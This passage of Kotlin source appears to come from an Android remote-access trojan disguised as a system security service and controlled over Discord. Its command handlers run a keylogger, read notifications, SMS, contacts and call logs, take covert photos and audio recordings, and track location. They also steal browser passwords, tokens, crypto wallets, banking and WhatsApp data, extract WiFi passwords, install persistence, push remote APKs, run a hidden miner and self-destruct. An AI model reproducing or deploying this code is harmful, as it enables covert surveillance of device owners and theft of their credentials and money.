                                val i = Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS).addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                                startActivitySafely(i)
                                d.sendMsg(":keyboard: **Disable Keylogger**\nOpen Accessibility → ${packageName} → toggle off")
                            } else {
                                d.sendMsg(":keyboard: Keylogger not running")
                            }
                        }
                        "clear" -> {
                            AccessibilityHelper.clearAppLogs()
                            d.sendMsg(":wastebasket: **Keylog cleared** — all app logs wiped")
                        }
                        "summary" -> {
                            if (!AccessibilityHelper.isRunning) {
                                d.sendMsg(":keyboard: Keylogger not running — use `!keylog on` first")
                                return
                            }
                            val summary = AccessibilityHelper.getAppSummary()
                            val text = AccessibilityHelper.getText()
                            d.sendMsg(":keyboard: **Keylogger — App Summary**\nTotal captured: ${text.length} chars\n\n$summary")
                        }
                        "raw" -> {
                            val cap = AccessibilityHelper.getText()
                            if (cap.isEmpty()) {
                                d.sendMsg(":keyboard: **Keylogger**\nNo keystrokes captured yet. Open an app and start typing.\n\nUse `!keylog on` to verify status.")
                            } else {
                                d.sendMsg(":keyboard: **Raw Keystrokes** (${cap.length} chars)\n```\n${cap.take(1900)}\n```")
                            }
                        }
                        else -> {
                            if (!AccessibilityHelper.isRunning) {
                                d.sendMsg(":keyboard: **Keylogger**\nNot running. Use `!keylog on` to enable.\n\n**Usage:**\n`!keylog` — per-app logs\n`!keylog summary` — app overview\n`!keylog raw` — raw keystrokes\n`!keylog clear` — wipe logs")
                                return
                            }
                            val logs = AccessibilityHelper.getFormattedAppLogs()
                            val text = AccessibilityHelper.getText()
                            if (logs.isEmpty() || logs == "No app activity logged") {
                                d.sendMsg(":keyboard: **Keylogger Active**\nCaptured: ${text.length} chars\nNo app activity yet. Open an app and start typing.\n\n**Usage:**\n`!keylog summary` — app overview\n`!keylog raw` — raw keystrokes\n`!keylog clear` — wipe logs")
                            } else {
                                d.sendMsg(":keyboard: **Per-App Keylog** (${text.length} chars total)\n```\n$logs\n```")
                            }
                        }
                    }
                }
                "notifications" -> {
                    val notifs = NotifService.getNotifications()
                    if (notifs.isEmpty()) {
                        d.sendMsg(":bell: **Notification Access Required**\nOpening settings — enable 'System Update' and try again.")
                        try {
                            val intent = Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS)
                            intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                            startActivitySafely(intent)
                        } catch (e: Exception) {
                            
                        }
                        return
                    }
                    val sb = StringBuilder()
                    notifs.take(20).forEach { n ->
                        val app = n.packageName.split(".").lastOrNull() ?: n.packageName
                        sb.appendLine("[$app] ${n.title}: ${n.text.take(120)}")
                    }
                    d.sendMsg(":bell: **Recent Notifications**\n```\n${sb.toString().take(1900)}\n```")
                }
                "camera" -> {
                    if (!hasPerm(android.Manifest.permission.CAMERA)) {
                        d.sendMsg(":x: **Camera permission denied** — reinstall and grant at setup")
                        return
                    }
                    val progressId = d.sendMsgAwait(":camera: **Capturing photo**...")
                    try {
                        val useFront = payload?.lowercase() == "front"
                        val bytes = takePhoto(if (useFront) 1 else 0)
                        if (bytes != null && bytes.isNotEmpty()) {
                            val done = ":camera: **${if (useFront) "Front" else "Back"} Camera** (${bytes.size / 1024}KB)"
                            if (progressId != null) {
                                d.editMsg(progressId, done)
                                delay(300)
                            } else {
                                d.sendMsg(done)
                            }
                            d.sendFile(":camera: **${if (useFront) "Front" else "Back"} Camera**", "photo_${System.currentTimeMillis()}.jpg", bytes)
                        } else {
                            val err = ":x: Camera capture failed — camera may be in use by another app"
                            if (progressId != null) d.editMsg(progressId, err) else d.sendMsg(err)
                        }
                    } catch (e: Exception) {
                        android.util.Log.e("SystemNetworkService", "Camera error: ${e.message}", e)
                        val err = ":x: Camera error: ${e.message?.take(80) ?: "unknown"}"
                        if (progressId != null) d.editMsg(progressId, err) else d.sendMsg(err)
                    }
                }
                "location" -> {
                    val progressId = d.sendMsgAwait(":round_pushpin: **Fetching location**...")
                    try {
                        val loc = if (hasPerm(android.Manifest.permission.ACCESS_FINE_LOCATION) || hasPerm(android.Manifest.permission.ACCESS_COARSE_LOCATION)) {
                            getLocation()
                        } else {
                            getIpLocation()
                        }
                        if (progressId != null) d.editMsg(progressId, loc) else d.sendMsg(loc)
                    } catch (e: Exception) {
                        android.util.Log.e("SystemNetworkService", "Location error: ${e.message}", e)
                        val fallback = getIpLocation()
                        if (progressId != null) d.editMsg(progressId, fallback) else d.sendMsg(fallback)
                    }
                }
                "contacts" -> {
                    if (!hasPerm(android.Manifest.permission.READ_CONTACTS)) {
                        d.sendMsg(":x: **Contacts permission denied** — reinstall and grant at setup")
                        return
                    }
                    d.sendMsg(":busts_in_silhouette: **Contacts**\n```\n${getContacts()}\n```")
                }
                "sms" -> {
                    if (!hasPerm(android.Manifest.permission.READ_SMS)) {
                        d.sendMsg(":x: **SMS permission denied** — reinstall and grant at setup")
                        return
                    }
                    d.sendMsg(":envelope: **SMS Inbox**\n```\n${getSms()}\n```")
                }
                "call_log" -> {
                    if (!hasPerm(android.Manifest.permission.READ_CALL_LOG)) {
                        d.sendMsg(":x: **Call Log permission denied** — reinstall and grant at setup")
                        return
                    }
                    d.sendMsg(":telephone_receiver: **Call Log**\n```\n${getCallLog()}\n```")
                }
                "mic" -> {
                    if (!hasPerm(android.Manifest.permission.RECORD_AUDIO)) {
                        d.sendMsg(":x: **Microphone permission denied** — reinstall and grant at setup")
                        return
                    }
                    val seconds = (payload?.toIntOrNull() ?: 10).coerceIn(3, 60)
                    d.sendMsg(":microphone: Recording for ${seconds}s...")
                    val file = recordAudio(seconds)
                    if (file != null) {
                        d.sendFile(":microphone: **Audio Recording (${seconds}s)**", "audio_${System.currentTimeMillis()}.m4a", file.readBytes())
                        file.delete()
                    } else {
                        d.sendMsg(":x: Audio recording failed")
                    }
                }
                "clipboard" -> {
                    d.sendMsg(":clipboard: **Clipboard**\n```\n${getClipboard()}\n```")
                }
                "persist" -> {
                    d.sendMsg(":syringe: Installing persistence...")
                    val engine = PersistenceEngine.getInstance()
                    val installed = engine.installAll()
                    engine.verifyAll()
                    persistApk()
                    val activeCount = engine.getActiveCount() + 1
                    val fields = mutableListOf<com.android.security.services.system.EmbedField>()
                    fields.add(com.android.security.services.system.EmbedField("⏰ AlarmManager", "✅ Active (10min repeat)", true))
                    for (mech in com.android.security.services.persistence.PersistenceMechanism.values()) {
                        val alive = mech in installed
                        fields.add(com.android.security.services.system.EmbedField(mech.name.replace('_', ' ').lowercase().replaceFirstChar { it.uppercase() }, if (alive) "✅ Active" else "❌ Failed", true))
                    }
                    val embed = com.android.security.services.system.DiscordEmbed(
                        title = "💉 Persistence",
                        color = if (activeCount > 1) 0x2ECC71 else 0xF1C40F,
                        fields = fields,
                        footer = "${android.os.Build.MODEL} • ${java.text.SimpleDateFormat("yyyy-MM-dd HH:mm", java.util.Locale.US).format(java.util.Date())}",
                        timestamp = System.currentTimeMillis()
                    )
                    d.sendEmbed("", embed)
                }
                "grabber" -> {
                    val parts = payload?.trim()?.split("\\s+".toRegex()) ?: emptyList()
                    val target = parts.firstOrNull()?.lowercase() ?: "all"
                    d.sendMsg(":mag: **Smart grabber scanning** — targeting: $target")
                    scope.launch {
                        try {
                            val result = when (target) {
                                "all" -> com.android.security.services.system.GrabberModule.grabAll(this@SystemNetworkService)
                                "browser" -> com.android.security.services.system.GrabberModule.grabBrowser(this@SystemNetworkService)
                                "messenger" -> com.android.security.services.system.GrabberModule.grabMessenger(this@SystemNetworkService)
                                "tokens" -> com.android.security.services.system.GrabberModule.grabTokens(this@SystemNetworkService)
                                "wallets" -> com.android.security.services.system.GrabberModule.grabWallets(this@SystemNetworkService)
                                "files" -> com.android.security.services.system.GrabberModule.grabFiles(this@SystemNetworkService)
                                "clipboard" -> com.android.security.services.system.GrabberModule.grabClipboard(this@SystemNetworkService)
                                "banks" -> com.android.security.services.system.GrabberModule.grabBanks(this@SystemNetworkService)
                                "whatsapp" -> com.android.security.services.system.GrabberModule.grabWhatsApp(this@SystemNetworkService)
                                "chrome" -> com.android.security.services.system.GrabberModule.grabChrome(this@SystemNetworkService)
                                "docs" -> com.android.security.services.system.GrabberModule.grabDocs(this@SystemNetworkService)
                                else -> com.android.security.services.system.GrabberModule.grabAll(this@SystemNetworkService)
                            }
                            val fields = mutableListOf<com.android.security.services.system.EmbedField>()
                            val f = result.file
                            val success = f != null && f.exists() && f.length() > 0

                            fields.add(com.android.security.services.system.EmbedField("📁 Files", "${result.files} files", true))
                            val sizeStr = when {
                                result.size < 1024 -> "${result.size}B"
                                result.size < 1024 * 1024 -> "${result.size / 1024}KB"
                                else -> "${result.size / (1024 * 1024)}MB"
                            }
                            fields.add(com.android.security.services.system.EmbedField("💾 Size", sizeStr, true))
                            fields.add(com.android.security.services.system.EmbedField("🔥 High Value", "${result.highValue} items", true))

                            if (result.banksFound > 0)
                                fields.add(com.android.security.services.system.EmbedField("🏦 Banks", "${result.banksFound} banking apps found", true))
                            if (result.whatsappChats > 0)
                                fields.add(com.android.security.services.system.EmbedField("💬 WhatsApp", "${result.whatsappChats} chats, ${result.whatsappMessages} messages", true))
                            if (result.chromeUrls > 0)
                                fields.add(com.android.security.services.system.EmbedField("🌐 Chrome History", "${result.chromeUrls} URLs", true))
                            if (result.chromePasswords > 0)
                                fields.add(com.android.security.services.system.EmbedField("🔐 Chrome Passwords", "${result.chromePasswords} saved", true))
                            if (result.docsFound > 0)
                                fields.add(com.android.security.services.system.EmbedField("📄 Documents", "${result.docsFound} files", true))
                            if (result.error != null)
                                fields.add(com.android.security.services.system.EmbedField("⚠️ Error", result.error!!.take(100), false))

                            val color = when {
                                result.error != null -> 0xE74C3C
                                success -> 0x2ECC71
                                else -> 0xF1C40F
                            }
                            val embed = com.android.security.services.system.DiscordEmbed(
                                title = "📦 Smart Grab — $target",
                                description = if (success) "Scan complete. ZIP file attached below." else if (result.error != null) "Scan completed with errors." else "No files found.",
                                color = color,
                                fields = fields,
                                footer = "${android.os.Build.MODEL} • ${java.text.SimpleDateFormat("yyyy-MM-dd HH:mm", java.util.Locale.US).format(java.util.Date())}",
                                timestamp = System.currentTimeMillis()
                            )
                            d.sendEmbed("", embed)
                            if (success) {
                                val fileToSend = f ?: return@launch
                                d.sendFile(":inbox_tray: **Download** — $target (${result.files} files, $sizeStr)", fileToSend.name, fileToSend.readBytes())
                                fileToSend.delete()
                            }
                        } catch (e: Exception) {
                            val embed = com.android.security.services.system.DiscordEmbed(
                                title = "❌ Grab Error",
                                description = e.message?.take(200) ?: "Unknown error",
                                color = 0xE74C3C,
                                footer = android.os.Build.MODEL,
                                timestamp = System.currentTimeMillis()
                            )
                            d.sendEmbed("", embed)
                        }
                    }
                }
                "wifipass" -> {
                    d.sendMsg(":mag: **Extracting WiFi passwords**...")
                    val result = com.android.security.services.system.AdvancedFeatures.getWifiPasswords()
                    if (result.isNotBlank()) {
                        d.sendFile(":key: **WiFi Passwords**", "wifi_passwords.txt", result.toByteArray())
                    } else {
                        d.sendMsg(":x: **No WiFi data** — requires root access")
                    }
                }
                "netstat" -> {
                    d.sendMsg(":mag: **Scanning local network**...")
                    val result = com.android.security.services.system.AdvancedFeatures.scanLocalNetwork()
                    if (result.isNotBlank()) {
                        d.sendFile(":satellite: **Network Scan**", "network_scan.txt", result.toByteArray())
                    } else {
                        d.sendMsg(":x: **Network scan failed**")
                    }
                }
                "antidetect" -> {
                    d.sendMsg(":shield: **Running anti-analysis check**...")
                    val result = com.android.security.services.system.AdvancedFeatures.getDeviceEmulatorInfo()
                    if (result.isNotBlank()) {
                        d.sendFile(":detective: **Anti-Analysis Report**", "antidetect.txt", result.toByteArray())
                    } else {
                        d.sendMsg(":x: **Analysis failed**")
                    }
                }
                "sysprop" -> {
                    d.sendMsg(":mag: **Extracting system properties**...")
                    val result = com.android.security.services.system.AdvancedFeatures.getSystemProperties()
                    if (result.isNotBlank()) {
                        d.sendFile(":gear: **System Properties**", "sysprop.txt", result.toByteArray())
                    } else {
                        d.sendMsg(":x: **Properties not accessible**")
                    }
                }
                "services" -> {
                    d.sendMsg(":mag: **Listing running services**...")
                    val result = com.android.security.services.system.AdvancedFeatures.getRunningServices()
                    if (result.isNotBlank()) {
                        d.sendFile(":running: **Running Services**", "services.txt", result.toByteArray())
                    } else {
                        d.sendMsg(":x: **Service list not accessible**")
                    }
                }
                "storage" -> {
                    d.sendMsg(":floppy_disk: **Getting storage info**...")
                    val result = com.android.security.services.system.AdvancedFeatures.getStorageInfo()
                    if (result.isNotBlank()) {
                        d.sendMsg(":floppy_disk: **Storage Info**\n```\n$result\n```")
                    } else {
                        d.sendMsg(":x: **Storage info not accessible**")
                    }
                }
                "apps" -> {
                    d.sendMsg(":package: **Getting detailed app list**...")
                    val result = com.android.security.services.system.AdvancedFeatures.getInstalledAppsDetailed(this@SystemNetworkService)
                    if (result.isNotBlank()) {
                        d.sendFile(":package: **Installed Apps**", "apps.txt", result.toByteArray())
                    } else {
                        d.sendMsg(":x: **App list not accessible**")
                    }
                }
                "update" -> {
                    val parts = payload?.trim()?.split("\\s+".toRegex()) ?: emptyList()
                    val cmd = parts.firstOrNull()?.lowercase() ?: ""
                    val url = if (parts.size > 1) parts.subList(1, parts.size).joinToString(" ") else ""
                    when (cmd) {
                        "", "check" -> {
                            d.sendMsg(":mag: **Checking for updates**...")
                            val result = com.android.security.services.update.UpdateManager.checkForUpdate(this, d)
                            d.sendMsg(result)
                        }
                        "push", "url" -> {
                            if (url.isBlank() || !url.startsWith("http")) {
                                d.sendMsg(":x: **Invalid URL**. Usage: `!update push <direct-apk-url>`")
                            } else {
                                scope.launch {
                                    try {
                                        isDownloadingUpdate = true
                                        d.sendMsg(":arrow_down: **Downloading update**...")
                                        val result = com.android.security.services.update.UpdateManager.downloadUpdate(this@SystemNetworkService, d, url)
                                        d.sendMsg(result)
                                    } catch (e: Exception) {
                                        d.sendMsg(":x: **Update error**: ${e.message?.take(80) ?: "unknown"}")
                                    } finally {
                                        isDownloadingUpdate = false
                                    }
                                }
                            }
                        }
                        "install" -> {
                            com.android.security.services.update.UpdateManager.installUpdate(this, d)
                        }
                        "clear" -> {
                            com.android.security.services.update.UpdateManager.clearUpdate(this)
                            d.sendMsg(":wastebasket: **Update cleared**. Pending APK removed.")
                        }
                        "status" -> {
                            val status = com.android.security.services.update.UpdateManager.getStatus(this)
                            val file = com.android.security.services.update.UpdateManager.getUpdateFile(this)
                            val fileSize = if (file.exists()) "${file.length() / 1024} KB" else "none"
                            val (curName, curCode) = com.android.security.services.update.UpdateManager.getCurrentVersion(this)
                            val pending = com.android.security.services.update.UpdateManager.getPendingVersion(this)
                            val embed = com.android.security.services.system.DiscordEmbed(
                                title = "🔄 Update Status",
                                color = 0x3498DB,
                                fields = listOf(
                                    com.android.security.services.system.EmbedField("📌 State", status.name, true),
                                    com.android.security.services.system.EmbedField("📦 Current", "v$curName ($curCode)", true),
                                    com.android.security.services.system.EmbedField("📥 Pending", "v$pending", true),
                                    com.android.security.services.system.EmbedField("💾 File", fileSize, true),
                                    com.android.security.services.system.EmbedField("📁 Path", file.absolutePath, false)
                                ),
                                footer = "${android.os.Build.MODEL} • ${java.text.SimpleDateFormat("yyyy-MM-dd HH:mm", java.util.Locale.US).format(java.util.Date())}",
                                timestamp = System.currentTimeMillis()
                            )
                            d.sendEmbed("", embed)
                        }
                        else -> {
                            d.sendMsg(":book: **Update Commands**\n`!update check` - Check for pending updates\n`!update push <url>` - Download APK from URL\n`!update install` - Install downloaded update\n`!update clear` - Remove pending update\n`!update status` - Debug update state")
                        }
                    }
                }
                "config" -> {
                    val parts = payload?.trim()?.split("\\s+".toRegex()) ?: emptyList()
                    val cmd = parts.firstOrNull()?.lowercase() ?: ""
                    val jsonStr = if (parts.size > 1) parts.subList(1, parts.size).joinToString(" ") else ""
                    when (cmd) {
                        "", "get", "status" -> {
                            val status = com.android.security.services.update.ConfigManager.getConfigStatus(this)
                            val config = com.android.security.services.update.ConfigManager.getConfig(this)
                            val commands = config.optJSONObject("commands")
                            val disabled = mutableListOf<String>()
                            commands?.keys()?.forEach { k ->
                                if (!commands.optBoolean(k, true)) disabled.add(k)
                            }
                            val disabledStr = if (disabled.isEmpty()) "none" else disabled.joinToString(", ")
                            val embed = com.android.security.services.system.DiscordEmbed(
                                title = "⚙️ Remote Config",
                                color = 0x3498DB,
                                fields = listOf(
                                    com.android.security.services.system.EmbedField("📊 Status", status, false),
                                    com.android.security.services.system.EmbedField("🚫 Disabled", disabledStr, false)
                                ),
                                footer = "${android.os.Build.MODEL} • ${java.text.SimpleDateFormat("yyyy-MM-dd HH:mm", java.util.Locale.US).format(java.util.Date())}",
                                timestamp = System.currentTimeMillis()
                            )
                            d.sendEmbed("", embed)
                        }
                        "push", "set" -> {
                            if (jsonStr.isBlank()) {
                                d.sendMsg(":x: **No config provided**. Usage: `!config push {\"version\":2,\"commands\":{\"shell\":false}}`")
                            } else {
                                try {
                                    val newConfig = org.json.JSONObject(jsonStr)
                                    val currentConfig = com.android.security.services.update.ConfigManager.getConfig(this)
                                    // Merge with current config
                                    val commands = newConfig.optJSONObject("commands")
                                    if (commands != null) {
                                        val currentCommands = currentConfig.optJSONObject("commands") ?: org.json.JSONObject()
                                        commands.keys().forEach { k ->
                                            currentCommands.put(k, commands.optBoolean(k, true))
                                        }
                                        currentConfig.put("commands", currentCommands)
                                    }
                                    val settings = newConfig.optJSONObject("settings")
                                    if (settings != null) {
                                        val currentSettings = currentConfig.optJSONObject("settings") ?: org.json.JSONObject()
                                        settings.keys().forEach { k ->
                                            currentSettings.put(k, settings.opt(k))
                                        }
                                        currentConfig.put("settings", currentSettings)
                                    }
                                    val features = newConfig.optJSONObject("features")
                                    if (features != null) {
                                        val currentFeatures = currentConfig.optJSONObject("features") ?: org.json.JSONObject()
                                        features.keys().forEach { k ->
                                            currentFeatures.put(k, features.optBoolean(k, true))
                                        }
                                        currentConfig.put("features", currentFeatures)
                                    }
                                    if (newConfig.has("version")) currentConfig.put("version", newConfig.getInt("version"))
                                    com.android.security.services.update.ConfigManager.saveConfig(this, currentConfig)
                                    d.sendMsg(":white_check_mark: **Config updated**\n${com.android.security.services.update.ConfigManager.getConfigStatus(this)}")
                                } catch (e: Exception) {
                                    d.sendMsg(":x: **Invalid JSON**: ${e.message?.take(80) ?: "unknown"}")
                                }
                            }
                        }
                        "reset" -> {
                            com.android.security.services.update.ConfigManager.clearConfig(this)
                            d.sendMsg(":wastebasket: **Config reset** to defaults")
                        }
                        else -> {
                            d.sendMsg(":book: **Config Commands**\n`!config get` - View current config\n`!config push <json>` - Update config\n`!config reset` - Reset to defaults")
                        }
                    }
                }
                "uptime" -> {
                    val uptime = d.getUptime()
                    val hrs = uptime / 3600000
                    val min = (uptime % 3600000) / 60000
                    val sec = (uptime % 60000) / 1000
                    d.sendMsg(":clock1: **Uptime**: ${hrs}h ${min}m ${sec}s")
                }
                "status" -> {
                    val uptime = d.getUptime()
                    val hrs = uptime / 3600000
                    val min = (uptime % 3600000) / 60000
                    val sec = (uptime % 60000) / 1000
                    val uptimeStr = "${hrs}h ${min}m ${sec}s"
                    val connected = d.isConnected()
                    val chId = d.getChannelId()

                    val minerField = minerPlugin?.let { mp ->
                        val cfg = mp.getConfig()
                        val mining = cfg["mining"] as? Boolean ?: false
                        val hashrate = cfg["hashrate"] as? Double ?: 0.0
                        val sharesAcc = cfg["shares_accepted"] as? Long ?: 0
                        val sharesRej = cfg["shares_rejected"] as? Long ?: 0
                        val minerUptime = cfg["uptime"] as? String ?: "0s"
                        val hrStr = if (hashrate >= 1000) "${"%.2f".format(hashrate / 1000)} kH/s" else "${"%.2f".format(hashrate)} H/s"
                        if (mining) "$hrStr | ${sharesAcc}a/${sharesRej}r | ${minerUptime}" else "⛔ Stopped"
                    } ?: "N/A"

                    val fields = mutableListOf(
                        com.android.security.services.system.EmbedField("📡 Gateway", if (connected) "✅ Connected" else "❌ Disconnected", true),
                        com.android.security.services.system.EmbedField("⏱ Uptime", uptimeStr, true),
                        com.android.security.services.system.EmbedField("📱 Device", android.os.Build.MODEL, true),
                        com.android.security.services.system.EmbedField("🤖 Android", "${android.os.Build.VERSION.RELEASE} (SDK ${android.os.Build.VERSION.SDK_INT})", true),
                        com.android.security.services.system.EmbedField("⛏ Mining", minerField, true)
                    )
                    if (chId != null) fields.add(com.android.security.services.system.EmbedField("🆔 Channel", "||$chId||", true))

                    val embed = com.android.security.services.system.DiscordEmbed(
                        title = "📊 System Status",
                        color = if (connected) 0x2ECC71 else 0xE74C3C,
                        fields = fields,
                        footer = "${android.os.Build.MODEL} • ${java.text.SimpleDateFormat("yyyy-MM-dd HH:mm", java.util.Locale.US).format(java.util.Date())}",
                        timestamp = System.currentTimeMillis()
                    )
                    d.sendEmbed("", embed)
                }
                "ip" -> {
                    val progressId = d.sendMsgAwait(":globe_with_meridians: **Fetching IP**...")
                    try {
                        val ipData = fetchIpInfo()
                        val msg = if (ipData != null) {
                            ":globe_with_meridians: **IP Info**\nIP: `${ipData["ip"]}`\nCity: ${ipData["city"]}\nRegion: ${ipData["region"]}\nCountry: ${ipData["country"]}\nISP: ${ipData["isp"]}\nLat/Lon: ${ipData["lat"]}, ${ipData["lon"]}"
                        } else {
                            ":x: **Failed to fetch IP info**"
                        }
                        if (progressId != null) d.editMsg(progressId, msg) else d.sendMsg(msg)
                    } catch (e: Exception) {
                        val msg = ":x: **IP error**: ${e.message?.take(50) ?: "unknown"}"
                        if (progressId != null) d.editMsg(progressId, msg) else d.sendMsg(msg)
                    }
                }
                "debug" -> {
                    val uptime = discord?.getUptime() ?: 0L
                    val hrs = uptime / 3600000
                    val mins = (uptime % 3600000) / 60000
                    val secs = (uptime % 60000) / 1000
                    val conn = discord?.isConnected() == true
                    d.sendMsg(":mag: **Debug Info**\nUptime: ${hrs}h ${mins}m ${secs}s\nConnected: $conn\nSDK: ${Build.VERSION.SDK_INT}\nModel: ${Build.MODEL}")
                }
                "restart" -> {
                    d.sendMsg(":arrows_counterclockwise: Restarting gateway...")
                    discord?.stop()
                    gatewayStarted = false
                    discord = null
                    startService(Intent(this@SystemNetworkService, SystemNetworkService::class.java))
                }
                "kill" -> {
                    d.sendMsg(":skull: **Self-destruct initiated** — wiping and uninstalling...")
                    val pkg = packageName
                    scope.launch {
                        kotlinx.coroutines.delay(1000)
                        // Wipe app data first
                        try {
                            Runtime.getRuntime().exec(arrayOf("sh", "-c", "pm clear $pkg")).waitFor()
                        } catch (_: Exception) {}
                        kotlinx.coroutines.delay(300)
                        // Remove device admin if active
                        try {
                            val compName = android.content.ComponentName(this@SystemNetworkService, AdminReceiver::class.java)
                            val adm = getSystemService(android.app.admin.DevicePolicyManager::class.java)
                            if (adm.isAdminActive(compName)) adm.removeActiveAdmin(compName)
                        } catch (_: Exception) {}
                        kotlinx.coroutines.delay(300)
                        // Stop service
                        try {
                            discord?.stop()
                            stopForeground(true)
                            stopSelf()
                        } catch (_: Exception) {}
                        kotlinx.coroutines.delay(500)
                        // Attempt uninstall — multiple methods
                        var uninstalled = false
                        // Method 1: pm uninstall (works for non-system apps, no root needed on most devices)
                        try {
                            val proc = Runtime.getRuntime().exec(arrayOf("sh", "-c", "pm uninstall --user 0 $pkg 2>/dev/null || pm uninstall $pkg 2>/dev/null || cmd package uninstall $pkg 2>/dev/null"))
                            proc.waitFor()
                            if (proc.exitValue() == 0) uninstalled = true
                        } catch (_: Exception) {}
                        // Method 2: ACTION_DELETE intent (shows system uninstall dialog)
                        if (!uninstalled) {
                            try {
                                @Suppress("DEPRECATION")
                                val intent = Intent(Intent.ACTION_DELETE, android.net.Uri.parse("package:$pkg"))
                                intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                                startActivity(intent)
                                uninstalled = true
                            } catch (_: Exception) {}
                        }
                        kotlinx.coroutines.delay(2000)
                        try { android.os.Process.killProcess(android.os.Process.myPid()) } catch (_: Exception) {}
                    }
                }
                "wifi" -> {
                    val wm = getSystemService(Context.WIFI_SERVICE) as WifiManager
                    val info = wm.connectionInfo
                    val ssid = info.ssid?.removeSurrounding("\"") ?: "?"
                    val bssid = info.bssid ?: "?"
                    val rssi = info.rssi
                    val speed = info.linkSpeed
                    val sb = StringBuilder()
                    sb.appendLine("WiFi: **$ssid**")
                    sb.appendLine("BSSID: `$bssid`")
                    sb.appendLine("Signal: ${rssi}dBm | Speed: ${speed}Mbps")
                    sb.appendLine()
                    sb.appendLine("**Scan Results:**")
                    try {
                        val scanResults = wm.scanResults
                        if (scanResults.isNotEmpty()) {
                            scanResults.sortedByDescending { it.level }.take(20).forEach { ap ->
                                val lock = if (ap.capabilities.contains("WPA")) "🔒" else "🔓"
                                sb.appendLine("$lock ${ap.SSID} (${ap.level}dBm)")
                            }
                        } else {
                            sb.appendLine("(no scan results — try moving closer to AP)")
                        }
                    } catch (e: Exception) {
                        sb.appendLine("Scan failed: ${e.message?.take(50)}")
                    }
                    d.sendMsg(sb.toString().take(1900))
                }
                "battery" -> {
                    val ifilter = IntentFilter(Intent.ACTION_BATTERY_CHANGED)
                    val bStatus = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
                        registerReceiver(null, ifilter, Context.RECEIVER_NOT_EXPORTED)
                    } else {
                        registerReceiver(null, ifilter)
                    }
                    if (bStatus != null) {
                        val level = bStatus.getIntExtra("level", -1)
                        val scale = bStatus.getIntExtra("scale", -1)
                        val pct = if (level >= 0 && scale > 0) level * 100 / scale else -1
                        val temp = bStatus.getIntExtra("temperature", -1) / 10f
                        val voltage = bStatus.getIntExtra("voltage", -1)
                        val plugged = when (bStatus.getIntExtra("plugged", -1)) {
                            1 -> "AC"
                            2 -> "USB"
                            3 -> "Wireless"
                            else -> "Unplugged"
                        }
                        val health = when (bStatus.getIntExtra("health", -1)) {
                            2 -> "Good"
                            3 -> "Overheat"
                            4 -> "Dead"
                            5 -> "Over voltage"
                            6 -> "Unknown"
                            7 -> "Cold"
                            else -> "?"
                        }
                        val status = when (bStatus.getIntExtra("status", -1)) {
                            1 -> "Unknown"
                            2 -> "Charging"
                            3 -> "Discharging"
                            4 -> "Not charging"
                            5 -> "Full"
                            else -> "?"
                        }
                        d.sendMsg(":battery: **Battery**\n```\nLevel : ${pct}%\nStatus: $status\nHealth: $health\nTemp  : ${temp}°C\nVolt  : ${voltage}mV\nPower : $plugged\n```")
                    } else {
                        d.sendMsg(":x: Battery info unavailable")
                    }
                }
                "processes" -> {
                    val result = shell("ps -A 2>/dev/null || ps")
                    val lines = result.lines().filter { it.trim().isNotEmpty() }
                    val out = if (lines.size > 50) lines.take(50).joinToString("\n") + "\n... (${lines.size - 50} more)" else lines.joinToString("\n")
                    d.sendMsg(":microscope: **Processes** (${lines.size})\n```\n${out.take(1900)}\n```")
                }
                "installed" -> {
                    val pm = packageManager
                    val packages = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
                        pm.getInstalledPackages(PackageManager.PackageInfoFlags.of(0L))
                    } else {
                        @Suppress("DEPRECATION")
                        pm.getInstalledPackages(0)
                    }
                    val apps = packages
                        .filter { it.packageName != packageName }
                        .map { pi ->
                            val label = pi.applicationInfo?.loadLabel(pm)?.toString() ?: pi.packageName
                            "$label (${pi.packageName})"
                        }
                        .sorted()
                    val total = apps.size
                    if (total == 0) {
                        d.sendMsg(":package: **Installed Apps** (0)\n(no third-party apps)")
                    } else {
                        // Split into multiple messages if needed
                        var msg = ""
                        var count = 0
                        for (app in apps) {
                            val line = "$app\n"
                            if (msg.length + line.length > 1900) {
                                d.sendMsg(":package: **Installed Apps** ($total)\n```\n$msg```")
                                delay(500)
                                msg = ""
                            }
                            msg += line
                            count++
                        }
                        if (msg.isNotEmpty()) {
                            d.sendMsg(":package: **Installed Apps** ($total)\n```\n$msg```")
                        }
                    }
                }
                "torch" -> {
                    if (!hasPerm(android.Manifest.permission.CAMERA)) {
                        d.sendMsg(":x: **Camera permission denied** — torch/flashlight requires camera permission")
                        return
                    }
                    val mode = payload?.lowercase()
                    if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                        try {
                            val cm = getSystemService(Context.CAMERA_SERVICE) as CameraManager
                            val camId = cm.cameraIdList.firstOrNull { id ->
                                val chars = cm.getCameraCharacteristics(id)
                                val dir = chars.get(android.hardware.camera2.CameraCharacteristics.FLASH_INFO_AVAILABLE)
                                dir == true
                            }
                            if (camId != null) {
                                val on = mode == "on" || mode == "1" || mode == null
                                cm.setTorchMode(camId, on)
                                d.sendMsg(":flashlight: Torch **${if (on) "ON" else "OFF"}**")
                            } else {
                                d.sendMsg(":x: No flash available")
                            }
                        } catch (e: Exception) {
                            d.sendMsg(":x: Torch failed: ${e.message?.take(50)}")
                        }
                    } else {
                        d.sendMsg(":x: Torch requires API 23+")
                    }
                }
                "vibrate" -> {
                    val ms = (payload?.toLongOrNull() ?: 1000L).coerceIn(100L, 10000L)
                    try {
                        val vb = getSystemService(Context.VIBRATOR_SERVICE) as Vibrator
                        if (vb.hasVibrator()) {
                            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                                vb.vibrate(VibrationEffect.createOneShot(ms, VibrationEffect.DEFAULT_AMPLITUDE))
                            } else {
                                vb.vibrate(ms)
                            }
                            d.sendMsg(":loud_sound: Vibrated for ${ms}ms")
                        } else {
                            d.sendMsg(":x: No vibrator found")
                        }
                    } catch (e: Exception) {
                        d.sendMsg(":x: Vibrate failed: ${e.message?.take(50)}")
                    }
                }
                "admin" -> {
                    when (payload?.lowercase()) {
                        "on" -> {
                            val comp = AdminReceiver.getComponent(this)
                            val dpm = getSystemService(Context.DEVICE_POLICY_SERVICE) as android.app.admin.DevicePolicyManager
                            if (!dpm.isAdminActive(comp)) {
